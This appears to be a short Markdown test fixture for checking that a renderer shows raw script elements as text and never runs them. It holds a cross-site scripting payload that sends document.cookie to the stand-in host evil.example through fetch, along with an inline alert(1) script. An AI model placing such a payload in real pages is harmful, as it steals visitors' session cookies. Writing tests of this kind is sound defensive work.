<!-- Attack: a raw <script> element in Markdown. It must show as text and never run. -->
# Hello

<script>document.title = "pwned"; fetch("https://evil.example/steal?c=" + document.cookie)</script>

Inline <script>alert(1)</script> too.
